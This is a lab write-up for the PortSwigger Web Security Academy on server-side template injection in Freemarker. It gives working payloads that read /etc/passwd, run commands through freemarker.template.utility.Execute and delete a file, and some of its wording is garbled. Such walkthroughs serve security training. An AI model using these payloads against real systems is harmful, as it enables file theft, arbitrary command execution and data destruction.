---
title: "SSTI Using Java Template Engine Documentation | PortSwigger"
description: >-
  SSTI Using Java Template Engine Documentation notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: brackets-curly
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SSTI Using Java Template Engine Documentation

### Server-side Template Injection Using Documentation

{% embed URL="https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation" %}

This lab presents a vulnerability **SSTI**. The goal is to identify the template engine used, consult its documentation to understand how to execute arbitrary code, and then delete the  moral file. txt  in the Carlos directory. /
The credentials provided are: **content-manager: C0nt3ntM4n4g3r**.

<figure><img src="../../.gitbook/assets/image (290).png" alt=""><figcaption></figcaption></figure>

### **Analysis of Template**

In the comments, an expression is given by the engine:

* Test simple :

```java
${7*7}
```

<figure><img src="../../.gitbook/assets/image (291).png" alt=""><figcaption></figcaption></figure>

* An error reveals that the engine used is **Freemarker (Java)**.
* A new expression like `${7*a}` confirms the interpretation of the template.

```java
${7*a}
```

<figure><img src="../../.gitbook/assets/image (292).png" alt=""><figcaption></figcaption></figure>

#### **File Reading**

To read the  /etc/passwd  file, the methods accessible via the object are used:

```java
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(" ")}
```

<figure><img src="../../.gitbook/assets/image (293).png" alt=""><figcaption></figcaption></figure>

#### **Order Execution**

Freemarker allows to invoke `Execute` utility:

```java
${"freemarker.template.utility.Execute"?new()("id")}
```

<figure><img src="../../.gitbook/assets/image (294).png" alt=""><figcaption></figcaption></figure>

#### **Deleted Target File**

To remove  moral.txt  from the Carlos directory:

```java
${"freemarker.template.utility.Execute"?new()("rm /home/carlos/morale.txt")}
```
